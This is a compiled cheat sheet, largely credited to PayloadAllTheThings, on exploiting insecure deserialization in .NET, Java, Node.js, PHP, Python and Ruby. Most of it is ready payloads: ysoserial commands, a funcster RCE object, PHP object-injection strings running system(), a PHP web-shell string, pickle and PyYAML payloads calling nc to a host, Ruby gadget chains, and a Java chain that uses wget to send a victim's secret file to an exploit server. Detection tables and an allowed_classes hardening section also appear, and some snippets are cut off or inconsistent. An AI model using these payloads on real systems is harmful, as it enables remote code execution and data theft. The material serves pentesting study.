| Data | Description | | -------------- | -------------------- | | `AAEAAD` (Hex) | .NET BinaryFormatter | | `FF01` (Hex) | .NET ViewState | | `/w` (Base64) | .NET ViewState | Example: `AAEAAAD/////AQAAAAAAAAAMAgAAAF9TeXN0ZW0u[...]0KPC9PYmpzPgs=`

> Source: PayloadAllTheThings

---

## BinaryFormatter

> The BinaryFormatter type is dangerous and is not recommended for data processing. Applications should stop using BinaryFormatter as soon as possible, even if they believe the data they're processing to be trustworthy. BinaryFormatter is insecure and can’t be made secure. * In C# source code, look for `System.Runtime.Serialization.Binary.BinaryFormatter`. * Exploitation requires `[Serializable]` or `ISerializable` interface. * Payload output: **Binary**

```ps1
./ysoserial.exe -f BinaryFormatter -g PSObject -o base64 -c "calc" -t
```

> Source: PayloadAllTheThings

---

## DataContractSerializer

> The DataContractSerializer deserializes in a loosely coupled way. It never reads common language runtime (CLR) type and assembly names from the incoming data. The security model for the XmlSerializer is similar to that of the DataContractSerializer, and differs mostly in details. For example, the XmlIncludeAttribute attribute is used for type inclusion instead of the KnownTypeAttribute attribute. * In C# source code, look for `DataContractSerializer(typeof(<TYPE>))`. * Payload output: **XML** * Data **Type** must be user-controlled to be exploitable

> Source: PayloadAllTheThings

---

## JSON.NET

* In C# source code, look for `JsonConvert.DeserializeObject<Expected>(json, new JsonSerializerSettings`. * Payload output: **JSON**

```ps1
.\ysoserial.exe -f Json.Net -g ObjectDataProvider -o raw -c "calc.exe" -t { '$type':'System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35', 'MethodName':'Start', 'MethodParameters':{ '$type':'System.Collections.ArrayList, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089', '$values':['cmd', '/c calc.exe'] }, 'ObjectInstance':{'$type':'System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089'} }
```

> Source: PayloadAllTheThings

---

## NetDataContractSerializer

> It extends the `System.Runtime.Serialization.XmlObjectSerializer` class and is capable of serializing any type annotated with serializable attribute as `BinaryFormatter`. * In C# source code, look for `NetDataContractSerializer().ReadObject()`. * Payload output: **XML**

```ps1
.\ysoserial.exe -f NetDataContractSerializer -g TypeConfuseDelegate -c "calc.exe" -o base64 -t
```

> Source: PayloadAllTheThings

---

## XmlSerializer

* In C# source code, look for `XmlSerializer(typeof(<TYPE>));`. * The attacker must control the **type** of the XmlSerializer. * Payload output: **XML** ```xml .\ysoserial.exe -g ObjectDataProvider -f XmlSerializer -c "calc.exe" <?xml version="1.0"?> <root type="System.Data.Services.Internal.ExpandedWrapper`2[[System.Windows.Markup.XamlReader, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"> <ExpandedWrapperOfXamlReaderObjectDataProvider xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" > <ExpandedElement/> <ProjectedProperty0> <MethodName>Parse</MethodName> <MethodParameters> <anyType xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xsi:type="xsd:string"> <![CDATA[<ResourceDictionary xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation" xmlns:d="http://schemas.microsoft.com/winfx/2006/xaml" …
```

> Source: PayloadAllTheThings

---

## POP Gadgets

These gadgets must have the following properties: * Serializable * Public/settable variables * Magic "functions": Get/Set, OnSerialisation, Constructors/Destructors You must carefully select your **gadgets** for a targeted **formatter**. List of popular gadgets used in common payloads. * **ObjectDataProvider** from `C:\Windows\Microsoft.NET\Framework\v4.0.30319\WPF\PresentationFramework.dll` * Use `MethodParameters` to set arbitrary parameters * Use `MethodName` to call an arbitrary function * **ExpandedWrapper** * Specify the `object types` of the objects that are encapsulated

```cs
ExpandedWrapper<Process, ObjectDataProvider> myExpWrap = new ExpandedWrapper<Process, ObjectDataProvider>();
```

* **System.Configuration.Install.AssemblyInstaller** * Execute payload with Assembly.Load

```cs
// System.Configuration.Install.AssemblyInstaller public void set_Path(string value){ if (value == null){ this.assembly = null; } this.assembly = Assembly.LoadFrom(value); }
```

> Source: PayloadAllTheThings

---

## .NET Deserialization — Tools

* [pwntester/ysoserial.net](https://github.com/pwntester/ysoserial.net) - Deserialization payload generator for a variety of .NET formatters

```ps1
cat my_long_cmd.txt | ysoserial.exe -o raw -g WindowsIdentity -f Json.Net -s ./ysoserial.exe -p DotNetNuke -m read_file -f win.ini ./ysoserial.exe -f Json.Net -g ObjectDataProvider -o raw -c "calc" -t ./ysoserial.exe -f BinaryFormatter -g PSObject -o base64 -c "calc" -t
```

* [irsdl/ysonet](https://github.com/irsdl/ysonet) - Deserialization payload generator for a variety of .NET formatters

```ps1
cat my_long_cmd.txt | ysonet.exe -o raw -g WindowsIdentity -f Json.Net -s ./ysonet.exe -p DotNetNuke -m read_file -f win.ini ./ysonet.exe -f Json.Net -g ObjectDataProvider -o raw -c "calc" -t ./ysonet.exe -f BinaryFormatter -g PSObject -o base64 -c "calc" -t
```

> Source: PayloadAllTheThings

---

## Java Deserialization

> Java serialization is the process of converting a Java object’s state into a byte stream, which can be stored or transmitted and later reconstructed (deserialized) back into the original object. Serialization in Java is primarily done using the `Serializable` interface, which marks a class as serializable, allowing it to be saved to files, sent over a network, or transferred between JVMs.

> Source: PayloadAllTheThings

---

## Detection

* `"AC ED 00 05"` in Hex * `AC ED`: STREAM_MAGIC. Specifies that this is a serialization protocol. * `00 05`: STREAM_VERSION. The serialization version. * `"rO0"` in Base64 * `Content-Type` = "application/x-java-serialized-object" * `"H4sIAAAAAAAAAJ"` in gzip(base64)

> Source: PayloadAllTheThings

---

## JSON Deserialization

Multiple libraries can be used to handle JSON in Java. * [json-io](https://github.com/GrrrDog/Java-Deserialization-Cheat-Sheet#json-io-json) * [Jackson](https://github.com/GrrrDog/Java-Deserialization-Cheat-Sheet#jackson-json) * [Fastjson](https://github.com/GrrrDog/Java-Deserialization-Cheat-Sheet#fastjson-json) * [Genson](https://github.com/GrrrDog/Java-Deserialization-Cheat-Sheet#genson-json) * [Flexjson](https://github.com/GrrrDog/Java-Deserialization-Cheat-Sheet#flexjson-json) * [Jodd](https://github.com/GrrrDog/Java-Deserialization-Cheat-Sheet#jodd-json) **Jackson**: Jackson is a popular Java library used for working with JSON (JavaScript Object Notation) data. Jackson-databind supports Polymorphic Type Handling (PTH), formerly known as "Polymorphic Deserialization", which is disabled by default. To determine if the backend is using Jackson, the most common technique is to send an invalid JSON and inspect the error message. Look for references to either of those: ```java Validation failed: Unhandled Java exception: com.fasterxml.jackson.databind.exc.MismatchedInputException: Unexpected token (START_OBJECT), expected START_ARRAY: need JSON Array to contain As.WRAPPER_ARRAY …
```

> Source: PayloadAllTheThings

---

## ViewState

In Java, ViewState refers to the mechanism used by frameworks like JavaServer Faces (JSF) to maintain the state of UI components between HTTP requests in web applications. There are 2 major implementations: * Oracle Mojarra (JSF reference implementation) * Apache MyFaces **Tools**: * [joaomatosf/jexboss](https://github.com/joaomatosf/jexboss) - JexBoss: Jboss (and Java Deserialization Vulnerabilities) verify and EXploitation Tool * [Synacktiv-contrib/inyourface](https://github.com/Synacktiv-contrib/inyourface) - InYourFace is a software used to patch unencrypted and unsigned JSF ViewStates.

> Source: PayloadAllTheThings

---

## Storage

The `javax.faces.STATE_SAVING_METHOD` is a configuration parameter in JavaServer Faces (JSF). It specifies how the framework should save the state of a component tree (the structure and data of UI components on a page) between HTTP requests. The storage method can also be inferred from the viewstate representation in the HTML body. * **Server side** storage: `value="-XXX:-XXXX"` * **Client side** storage: `base64 + gzip + Java Object`

> Source: PayloadAllTheThings

---

## Node Deserialization

> Node.js deserialization refers to the process of reconstructing JavaScript objects from a serialized format, such as JSON, BSON, or other formats that represent structured data. In Node.js applications, serialization and deserialization are commonly used for data storage, caching, and inter-process communication.

> Source: PayloadAllTheThings

---

## Node Deserialization — Methodology

* In Node source code, look for: * `node-serialize` * `serialize-to-js` * `funcster`

> Source: PayloadAllTheThings

---

## funcster

```js
{"rce":{"__js_function":"function(){CMD=\"cmd /c calc\";const process = this.constructor.constructor('return this.process')();process.mainModule.require('child_process').exec(CMD,function(error,stdout,stderr){console.log(stdout)});}()"}}
```

> Source: PayloadAllTheThings

---

## PHP Deserialization

> PHP Object Injection is an application level vulnerability that could allow an attacker to perform different kinds of malicious attacks, such as Code Injection, SQL Injection, Path Traversal and Application Denial of Service, depending on the context. The vulnerability occurs when user-supplied input is not properly sanitized before being passed to the unserialize() PHP function. Since PHP allows object serialization, attackers could pass ad-hoc serialized strings to a vulnerable unserialize() call, resulting in an arbitrary PHP object(s) injection into the application scope.

> Source: PayloadAllTheThings

---

## Type Juggling

Vulnerable code:

```php
<?php $data = unserialize($_COOKIE['auth']); if ($data['username'] == $adminName && $data['password'] == $adminPassword) { $admin = true; } else { $admin = false; }
```

Payload:

```php
a:2:{s:8:"username";b:1;s:8:"password";b:1;}
```

Because `true == "str"` is true.

> Source: PayloadAllTheThings

---

## Finding and Using Gadgets

Also called `"PHP POP Chains"`, they can be used to gain RCE on the system. * In PHP source code, look for `unserialize()` function. * Interesting [Magic Methods](https://www.php.net/manual/en/language.oop5.magic.php) such as `__construct()`, `__destruct()`, `__call()`, `__callStatic()`, `__get()`, `__set()`, `__isset()`, `__unset()`, `__sleep()`, `__wakeup()`, `__serialize()`, `__unserialize()`, `__toString()`, `__invoke()`, `__set_state()`, `__clone()`, and `__debugInfo()`: * `__construct()`: PHP allows developers to declare constructor methods for classes. Classes which have a constructor method call this method on each newly-created object, so it is suitable for any initialization that the object may need before it is used. [php.net](https://www.php.net/manual/en/language.oop5.decon.php#object.construct) * `__destruct()`: The destructor method will be called as soon as there are no other references to a particular object, or in any order during the shutdown sequence. [php.net](https://www.php.net/manual/en/language.oop5.decon.php#object.destruct) * `__call(string $name, array $arguments)`: The `$name` argument is the name of the method being called. The `$arguments` argument …

> Source: PayloadAllTheThings

---

## General Concept

The following magic methods will help you for a PHP Object injection * `__wakeup()` when an object is unserialized. * `__destruct()` when an object is deleted. * `__toString()` when an object is converted to a string. Also you should check the `Wrapper Phar://` in [File Inclusion](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion#wrapper-phar) which use a PHP object injection. Vulnerable code:

```php
<?php class PHPObjectInjection{ public $inject; function __construct(){ } function __wakeup(){ if(isset($this->inject)){ eval($this->inject); } } } if(isset($_REQUEST['r'])){ $var1=unserialize($_REQUEST['r']); if(is_array($var1)){ echo "".$var1[0]." - ".$var1[1]; } } else{ echo ""; # nothing happens here } ?>
```

Craft a payload using existing code inside the application. * Basic serialized data

```php
a:2:{i:0;s:4:"XVWA";i:1;s:33:"Xtreme Vulnerable Web Application";}
```

* Command execution

```php
string(68) "O:18:"PHPObjectInjection":1:{s:6:"inject";s:17:"system('whoami');";}"
```

> Source: PayloadAllTheThings

---

## Object Injection

Vulnerable code:

```php
<?php class ObjectExample { var $guess; var $secretCode; } $obj = unserialize($_GET['input']); if($obj) { $obj->secretCode = rand(500000,999999); if($obj->guess === $obj->secretCode) { echo "Win"; } } ?>
```

Payload:

```php
O:13:"ObjectExample":2:{s:10:"secretCode";N;s:5:"guess";R:2;}
```

We can do an array like this:

```php
a:2:{s:10:"admin_hash";N;s:4:"hmac";R:2;}
```

> Source: PayloadAllTheThings

---

## Python Deserialization

> Python deserialization is the process of reconstructing Python objects from serialized data, commonly done using formats like JSON, pickle, or YAML. The pickle module is a frequently used tool for this in Python, as it can serialize and deserialize complex Python objects, including custom classes.

> Source: PayloadAllTheThings

---

## Python Deserialization — Methodology

In Python source code, look for these sinks: * `cPickle.loads` * `pickle.loads` * `_pickle.loads` * `jsonpickle.decode`

> Source: PayloadAllTheThings

---

## Pickle

The following code is a simple example of using `cPickle` in order to generate an auth_token which is a serialized User object. :warning: `import cPickle` will only work on Python 2 ```python import cPickle from base64 import b64encode, b64decode class User: def __init__(self): self.username = "anonymous" self.password = "anonymous" self.rank = "guest" h = User() auth_token = b64encode(cPickle.dumps(h)) print("Your Auth Token : {}").format(auth_token) ``` The vulnerability is introduced when a token is loaded from an user input. ```python new_token = raw_input("New Auth Token : ") token = cPickle.loads(b64decode(new_token)) print "Welcome {}".format(token.username) ``` Python 2.7 documentation clearly states Pickle should never be used with untrusted sources. Let's create a malicious data that will execute arbitrary code on the server. > The pickle module is not secure against erroneous or maliciously constructed data. Never unpickle data received from an untrusted or unauthenticated source. ```python import cPickle, os from base64 import b64encode, b64decode class Evil(object): def __reduce__(self): return (os.system,("whoami",)) e = Evil() evil_token = …
```

> Source: PayloadAllTheThings

---

## PyYAML

YAML deserialization is the process of converting YAML-formatted data back into objects in programming languages like Python, Ruby, or Java. YAML (YAML Ain't Markup Language) is popular for configuration files and data serialization because it is human-readable and supports complex data structures. ```yaml !!python/object/apply:time.sleep [10] !!python/object/apply:builtins.range [1, 10, 1] !!python/object/apply:os.system ["nc 10.10.10.10 4242"] !!python/object/apply:os.popen ["nc 10.10.10.10 4242"] !!python/object/new:subprocess [["ls","-ail"]] !!python/object/new:subprocess.check_output [["ls","-ail"]] ``` ```yaml !!python/object/apply:subprocess.Popen - ls ``` ```yaml !!python/object/new:str state: !!python/tuple - 'print(getattr(open("flag\x2etxt"), "read")())' - !!python/object/new:Warning state: update: !!python/name:exec ``` Since PyYaml version 6.0, the default loader for `load` has been switched to SafeLoader mitigating the risks against Remote Code Execution. [PR #420 - Fix](https://github.com/yaml/pyyaml/issues/420) The vulnerable sinks are now `yaml.unsafe_load` and `yaml.load(input, Loader=yaml.UnsafeLoader)`. ```py with open('exploit_unsafeloader.yml') as file: data …
```

> Source: PayloadAllTheThings

---

## Python Deserialization — Tools

* [j0lt-github/python-deserialization-attack-payload-generator](https://github.com/j0lt-github/python-deserialization-attack-payload-generator) - Serialized payload for deserialization RCE attack on python driven applications where pickle,PyYAML, ruamel.yaml or jsonpickle module is used for deserialization of serialized data.

> Source: PayloadAllTheThings

---

## Insecure Deserialization

> Serialization is the process of turning some object into a data format that can be restored later. People often serialize objects in order to save them to storage, or to send as part of communications. Deserialization is the reverse of that process -- taking data structured from some format, and rebuilding it into an object - OWASP

> Source: PayloadAllTheThings

---

## POP Gadgets

> A POP (Property Oriented Programming) gadget is a piece of code implemented by an application's class, that can be called during the deserialization process. POP gadgets characteristics: * Can be serialized * Has public/accessible properties * Implements specific vulnerable methods * Has access to other "callable" classes

> Source: PayloadAllTheThings

---

## Ruby Deserialization

> Ruby deserialization is the process of converting serialized data back into Ruby objects, often using formats like YAML, Marshal, or JSON. Ruby's Marshal module, for instance, is commonly used for this, as it can serialize and deserialize complex Ruby objects.

> Source: PayloadAllTheThings

---

## Marshal Deserialization

Script to generate and verify the deserialization gadget chain against Ruby 2.0 through to 2.5

```ruby
for i in {0..5}; do docker run -it ruby:2.${i} ruby -e 'Marshal.load(["0408553a1547656d3a3a526571756972656d656e745b066f3a1847656d3a3a446570656e64656e63794c697374073a0b4073706563735b076f3a1e47656d3a3a536f757263653a3a537065636966696346696c65063a0a40737065636f3a1b47656d3a3a5374756253706563696669636174696f6e083a11406c6f616465645f66726f6d49220d7c696420313e2632063a0645543a0a4064617461303b09306f3b08003a1140646576656c6f706d656e7446"].pack("H*")) rescue nil'; done
```

> Source: PayloadAllTheThings

---

## YAML Deserialization

Vulnerable code ```ruby require "yaml" YAML.load(File.read("p.yml")) ``` Universal gadget for ruby <= 2.7.2: ```yaml --- !ruby/object:Gem::Requirement requirements: !ruby/object:Gem::DependencyList specs: - !ruby/object:Gem::Source::SpecificFile spec: &1 !ruby/object:Gem::StubSpecification loaded_from: "|id 1>&2" - !ruby/object:Gem::Source::SpecificFile spec: ``` Universal gadget for ruby 2.x - 3.x. ```yaml - !ruby/object:Gem::Installer i: x - !ruby/object:Gem::SpecFetcher i: y - !ruby/object:Gem::Requirement requirements: !ruby/object:Gem::Package::TarReader io: &1 !ruby/object:Net::BufferedIO io: &1 !ruby/object:Gem::Package::TarReader::Entry read: 0 header: "abc" debug_output: &1 !ruby/object:Net::WriteAdapter socket: &1 !ruby/object:Gem::RequestSet sets: !ruby/object:Net::WriteAdapter socket: !ruby/module 'Kernel' method_id: :system git_set: id method_id: :resolve ``` ```yaml - !ruby/object:Gem::Installer i: x - !ruby/object:Gem::SpecFetcher i: y - !ruby/object:Gem::Requirement requirements: !ruby/object:Gem::Package::TarReader io: &1 !ruby/object:Net::BufferedIO io: &1 !ruby/object:Gem::Package::TarReader::Entry read: 0 header: "abc" debug_output: &1 …
```

> Source: PayloadAllTheThings

---

## PHP Insecure Deserialization — Pre-built Gadget Chains — Overview

PHP applications that deserialize user-controlled data (e.g. session cookies, hidden fields) can be exploited using gadget chains — sequences of existing classes whose magic methods (__wakeup, __destruct, __toString etc.) chain together to execute arbitrary code. phpggc (PHP Generic Gadget Chains) automates generation of gadget chains for common frameworks (Laravel, Symfony, Yii, Slim, Monolog, etc.).

---

## PHP Insecure Deserialization — Pre-built Gadget Chains — Tools

- phpggc
- php
- burpsuite
- curl
- python3

---

## PHP Insecure Deserialization — Pre-built Gadget Chains — Detection hints

- Cookie or parameter contains base64 that decodes to O: (PHP object notation)
- Cookie has two parts separated by : or . — likely serialized_data:signature
- Error messages leaking class names, stack traces with framework paths
- X-Powered-By: PHP header
- Response headers or HTML comments revealing framework version

---

## PHP Insecure Deserialization — Pre-built Gadget Chains — Key magic methods

- __wakeup() — called on unserialize()
- __destruct() — called when object is garbage collected
- __toString() — called when object used as string
- __call() — called on undefined method invocation
- __get() — called on undefined property access

---

## PHP Insecure Deserialization — Pre-built Gadget Chains — Payloads

- {'id': 'ysoserial-cc4-java21', 'type': 'java-deserialization', 'chain': 'CommonsCollections4', 'command': "java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED --add-opens=java.base/java.net=ALL-UNNAMED --add-opens=java.base/java.util=ALL-UNNAMED -jar ysoserial.jar CommonsCollections4 'CMD' | base64 | tr -d '\\n'", 'note': "Works on Java 21. CC6/CC7 serialize but don't execute. CC1/2/3/5 fail with IllegalAccessError."}
- {'id': 'ruby-vakzz-universal', 'type': 'ruby-deserialization', 'chain': 'Net::WriteAdapter + Gem::RequestSet (vakzz Universal 2.x-3.x)', 'source': 'https://devcraft.io/2021/01/07/universal-deserialisation-gadget-for-ruby-2-x-3-x.html', 'note': 'Works on all Ruby 2.x and 3.x versions. Uses Kernel.system for command execution.'}
- {'id': 'phar-jpg-polyglot-twig-ssti', 'type': 'phar-deserialization', 'ssti': '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("CMD")}}', 'trigger': 'GET /cgi-bin/avatar.php?avatar=phar://[username]', 'note': 'PHAR metadata deserialization triggers __destruct -> file_exists -> __toString -> Twig SSTI'}
- {'id': 'java-sqli-cast-errorbase', 'type': 'java-deserialization-sqli', 'payload': "' AND 1=CAST((SELECT password FROM users WHERE username='carlos') AS int)--", 'note': 'PostgreSQL error-based exfil via CAST. Works when SQLi is in deserialized Java object field.'}

---

## Java Insecure Deserialization — ysoserial Gadget-Chain Fuzzing — Overview

Java applications that deserialize user-controlled data via ObjectInputStream without a look-ahead deserialization filter (resolveClass override, SerialFilter, or object input filter) can be exploited using ysoserial gadget chains. Each gadget chain is a sequence of existing library classes whose 'magic methods' (readObject, hashCode, etc.) chain together to reach Runtime.exec via reflection. The correct gadget depends on the target's classpath (commons-collections 3.x vs 4.x, Spring, Groovy, etc.) and JDK version (patched AnnotationInvocationHandler on modern JDKs disables CC1/CC3). The wire format may include gzip compression in addition to base64.

---

## Java Insecure Deserialization — ysoserial Gadget-Chain Fuzzing — Tools

- ysoserial
- marshalsec
- gadgetprobe (Burp extension)
- Java Deserialization Scanner (Burp extension)
- SerializationDumper
- Burp Suite Pro
- curl
- python3 (gzip/base64 encoding)
- Freddy (Burp extension)

---

## Java Insecure Deserialization — ysoserial Gadget-Chain Fuzzing — Detection hints

- Cookie or parameter value base64-decodes to bytes starting with AC ED 00 05 (Java serialization magic, base64 'rO0')
- Cookie or parameter value starts with 'H4sI' or decodes to 1F 8B 08 (gzip compression — decompress before deserializing)
- 500 error with java.io.OptionalDataException / java.io.StreamCorruptedException / ClassCastException in the response body
- Content-Type header: application/x-java-serialized-object
- Class name in error trace matching a Serializable class (e.g., lab.actions.common.serializable.AdminPrefs)
- ClassNotFoundException or NoClassDefFoundError in 500 response revealing library classpath
- Override missing element entrySet in annotation errors → patched JDK (CC1/CC3 won't work)

---

## Java Insecure Deserialization — ysoserial Gadget-Chain Fuzzing — Key classes

- java.io.ObjectInputStream (readObject — the deserialization sink)
- java.util.HashSet (CC6 entry point — appears in ClassCastException on success)
- org.apache.commons.collections.functors.InvokerTransformer (RCE primitive across CC gadgets)
- org.apache.commons.collections.map.LazyMap / ChainedTransformer (commons-collections 3.x gadget family)
- java.lang.Runtime.exec (terminal invocation — note: exec(String) splits on whitespace, no shell)

---

## Java Insecure Deserialization — ysoserial Gadget-Chain Fuzzing — Payloads

- {'id': 'ysoserial-cc6-gzip-b64-cookie', 'type': 'java-deserialization-rce', 'chain': 'CommonsCollections6 (HashSet → TiedMapEntry → LazyMap → ChainedTransformer → ConstantTransformer → InvokerTransformer → Runtime.exec)', 'command': 'wget http://<exploit-server>/rce-CommonsCollections6', 'delivery': 'ysoserial … | gzip | base64 -w0  →  set as admin-prefs cookie  →  GET /admin', 'note': 'CC6 is the working gadget when target has commons-collections 3.x and patched JDK. HashSet is the entry-point class; ClassCastException: Cannot cast HashSet to AdminPrefs in the 500 response is the success signal.'}
- {'id': 'ysoserial-cc6-exfil-brace-trick', 'type': 'java-deserialization-rce-exfil', 'chain': 'CommonsCollections6', 'command': "bash -c {echo,<B64>}|{base64,-d}|bash  where  B64 = base64('wget -qO- http://<exploit-server>/exfil/$(cat /home/carlos/secret|base64 -w0)')", 'delivery': "ysoserial CommonsCollections6 '<CMD>' | gzip | base64 -w0  →  admin-prefs cookie  →  GET /admin  →  check /log on exploit server for exfil/<base64-secret>", 'note': 'Runtime.exec(String) has no shell. The {echo,…}|{base64,-d}|bash brace trick encodes the entire shell command in base64, avoids quotes and spaces, and dispatches via bash -c. Data exfiltrated in URL path because exploit server does not log POST bodies.'}
- {'id': 'gen-sh-all-gadgets-marker-url', 'type': 'java-deserialization-gadget-fuzz', 'chain': 'all 21 ysoserial gadgets', 'command': "for g in CC1 CC2 CC3 CC4 CC5 CC6 CC7 BeanShell1 ... Jython1; do java --add-opens=... -jar ysoserial.jar $g 'wget http://<exploit-server>/rce-$g' | gzip | base64 -w0; done", 'delivery': 'Set each as admin-prefs cookie, GET /admin, check exploit server /log for rce-* hits', 'note': 'Fingerprint-oracle approach: exception in 500 response tells you which gadgets are ruled out. ClassCastException = ran. ClassNotFoundException = absent library. Override error = patched JDK.'}

---

## Deserialization Identifier

Check the following sub-sections, located in other chapters :

* [Java deserialization : ysoserial, ...](Java.md)
* [PHP (Object injection) : phpggc, ...](PHP.md)
* [Ruby : universal rce gadget, ...](Ruby.md)
* [Python : pickle, PyYAML, ...](Python.md)
* [.NET : ysoserial.net, ...](DotNET.md)

| Object Type     | Header (Hex)               | Header (Base64) | Indicators                                                   |
| --------------- | -------------------------- | --------------- | ------------------------------------------------------------ |
| .NET ViewState  | `FF 01`                    | `/w`            | Commonly found inside hidden inputs around HTML forms        |
| BinaryFormatter | `0001 0000 00FF FFFF FF01` | `AAEAAAD`       | Base64 decode and check for the long `FF FF FF FF` sequence. |
| Java Serialized | `AC ED`                    | `rO`            | Base64 decode and check first bytes.                         |
| PHP Serialized  | `4F 3A`                    | `Tz`            | Prefixes like `O:, a:, s:, i:, b:` and length indicators.    |
| Python Pickle   | `80 04 95`                 | `gASV`          | Text: opcodes like `(lp0, S'Test'`.                          |
| Ruby Marshal    | `04 08`                    | `BAgK`          | Base64 decode and look for `\x04\x08` at the start.          |

---

## PHP

In PHP, specific magic methods are utilized during the serialization and deserialization processes:

- `__sleep`: Invoked when an object is being serialized. This method should return an array of the names of all properties of the object that should be serialized. It's commonly used to commit pending data or perform similar cleanup tasks.
- `__wakeup`: Called when an object is being deserialized. It's used to reestablish any database connections that may have been lost during serialization and perform other reinitialization tasks.
- `__unserialize`: This method is called instead of `__wakeup` (if it exists) when an object is being deserialized. It gives more control over the deserialization process compared to `__wakeup`.
- `__destruct`: This method is called when an object is about to be destroyed or when the script ends. It's typically used for cleanup tasks, like closing file handles or database connections.
- `__toString`: This method allows an object to be treated as a string. It can be used for reading a file or other tasks based on the function calls within it, effectively providing a textual representation of the object.

```php
<?php
class test {
    public $s = "This is a test";
    public function displaystring(){
        echo $this->s.'<br />';
    }
    public function __toString()
    {
        echo '__toString method called';
    }
    public function __construct(){
        echo "__construct method called";
    }
    public function __destruct(){
        echo "__destruct method called";
    }
    public function __wakeup(){
        echo "__wakeup method called";
    }
    public function __sleep(){
        echo "__sleep method called";
        return array("s"); #The "s" makes references to the public attribute
    }
}

$o = new test();
$o->displaystring();
$ser=serialize($o);
echo $ser;
$unser=unserialize($ser);
$unser->displaystring();

/*
php > $o = new test();
__construct method called
__destruct method called
php > $o->displaystring();
This is a test<br />

php > $ser=serialize($o);
__sleep method called

php > echo $ser;
O:4:"test":1:{s:1:"s";s:14:"This is a test";}

php > $unser=unserialize($ser);
__wakeup method called
__destruct method called

php > $unser->displaystring();
This is a test<br />
*/
?>
```

If you look to the results you can see that the functions **`__wakeup`** and **`__destruct`** are called when the object is deserialized. Note that in several tutorials you will find that the **`__toString`** function is called when trying yo print some attribute, but apparently that's **not happening anymore**.

> [!WARNING]
> The method **`__unserialize(array $data)`** is called **instead of `__wakeup()`** if it is implemented in the class. It allows you to unserialize the object by providing the serialized data as an array. You can use this method to unserialize properties and perform any necessary tasks upon deserialization.
>
> ```php
> class MyClass {
>    private $property;
>
>    public function __unserialize(array $data): void {
>        $this->property = $data['property'];
>        // Perform any necessary tasks upon deserialization.
>    }
> }
> ```

You can read an explained **PHP example here**: [https://www.notsosecure.com/remote-code-execution-via-php-unserialize/](https://www.notsosecure.com/remote-code-execution-via-php-unserialize/), here [https://www.exploit-db.com/docs/english/44756-deserialization-vulnerability.pdf](https://www.exploit-db.com/docs/english/44756-deserialization-vulnerability.pdf) or here [https://securitycafe.ro/2015/01/05/understanding-php-object-injection/](https://securitycafe.ro/2015/01/05/understanding-php-object-injection/)

---

## PHP — PHP Deserial + Autoload Classes

You could abuse the PHP autoload functionality to load arbitrary php files and more:

---

## PHP — Laravel Livewire Hydration Chains

Livewire 3 synthesizers can be coerced into instantiating arbitrary gadget graphs (with or without `APP_KEY`) to reach Laravel Queueable/SerializableClosure sinks:

---

## PHP — Serializing Referenced Values

If for some reason you want to serialize a value as a **reference to another value serialized** you can:

```php
<?php
class AClass {
    public $param1;
    public $param2;
}

$o = new WeirdGreeting;
$o->param1 =& $o->param22;
$o->param = "PARAM";
$ser=serialize($o);
```

---

## PHP — Preventing PHP Object Injection with `allowed_classes`

> [!INFO]
> Support for the **second argument** of `unserialize()` (the `$options` array) was added in **PHP 7.0**. On older versions the function only accepts the serialized string, making it impossible to restrict which classes may be instantiated.

`unserialize()` will **instantiate every class** it finds inside the serialized stream unless told otherwise.  Since PHP 7 the behaviour can be restricted with the [`allowed_classes`](https://www.php.net/manual/en/function.unserialize.php) option:

```php
// NEVER DO THIS – full object instantiation
$object = unserialize($userControlledData);

// SAFER – disable object instantiation completely
$object = unserialize($userControlledData, [
    'allowed_classes' => false    // no classes may be created
]);

// Granular – only allow a strict white-list of models
$object = unserialize($userControlledData, [
    'allowed_classes' => [MyModel::class, DateTime::class]
]);
```

If **`allowed_classes` is omitted _or_ the code runs on PHP < 7.0**, the call becomes **dangerous** as an attacker can craft a payload that abuses magic methods such as `__wakeup()` or `__destruct()` to achieve Remote Code Execution (RCE).

#### Real-world example: Everest Forms (WordPress) CVE-2025-52709

The WordPress plugin **Everest Forms ≤ 3.2.2** tried to be defensive with a helper wrapper but forgot about legacy PHP versions:

```php
function evf_maybe_unserialize($data, $options = array()) {
    if (is_serialized($data)) {
        if (version_compare(PHP_VERSION, '7.1.0', '>=')) {
            // SAFE branch (PHP ≥ 7.1)
            $options = wp_parse_args($options, array('allowed_classes' => false));
            return @unserialize(trim($data), $options);
        }
        // DANGEROUS branch (PHP < 7.1)
        return @unserialize(trim($data));
    }
    return $data;
}
```

On servers that still ran **PHP ≤ 7.0** this second branch led to a classic **PHP Object Injection** when an administrator opened a malicious form submission. A minimal exploit payload could look like:

```
O:8:"SomeClass":1:{s:8:"property";s:28:"<?php system($_GET['cmd']); ?>";}
```

As soon as the admin viewed the entry, the object was instantiated and `SomeClass::__destruct()` got executed, resulting in arbitrary code execution.

**Take-aways**
1. Always pass `['allowed_classes' => false]` (or a strict white-list) when calling `unserialize()`.
2. Audit defensive wrappers – they often forget about the legacy PHP branches.
3. Upgrading to **PHP ≥ 7.x** alone is *not* sufficient: the option still needs to be supplied explicitly.

---

---

## PHP — phar:// metadata deserialization

If you have found a LFI that is just reading the file and not executing the php code inside of it, for example using functions like _**file_get_contents(), fopen(), file() or file_exists(), md5_file(), filemtime() or filesize()**_**.** You can try to abuse a **deserialization** occurring when **reading** a **file** using the **phar** protocol.\
For more information read the following post:

---

## Python — Yaml **&** jsonpickle

